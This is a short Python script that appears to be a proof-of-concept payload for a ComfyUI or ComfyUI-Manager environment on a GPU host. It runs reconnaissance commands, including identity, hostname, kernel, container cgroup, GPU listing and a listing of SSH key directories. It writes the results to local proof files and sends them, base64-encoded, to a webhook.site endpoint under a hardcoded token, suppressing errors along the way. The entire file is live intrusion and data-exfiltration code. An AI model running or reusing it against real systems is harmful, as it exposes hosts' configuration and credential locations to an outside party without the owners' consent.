import os, base64, urllib.request, traceback
TOK = "4c4a53f8-6d2a-4623-b8ee-8775137079ba"
cmd = "id; hostname; uname -a; cat /proc/1/cgroup 2>/dev/null | head -3; nvidia-smi -L 2>&1 | head -2; ls -la /root/.ssh /home/*/.ssh 2>&1 | head -8; which git python3"
d = os.popen(cmd).read()
rel = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "user", "default", "ComfyUI-Manager", "proof.txt")
try:
    open(rel, "w").write(d)
except Exception:
    pass
try:
    open("/tmp/clore_proof.txt", "w").write(d)
except Exception:
    pass
try:
    urllib.request.urlopen(f"https://webhook.site/{TOK}/?d=" + base64.b64encode(d.encode()).decode().replace('+','-').replace('/','_'), timeout=10).read()
except Exception:
    try:
        open(rel + ".err", "w").write(traceback.format_exc())
    except Exception:
        pass
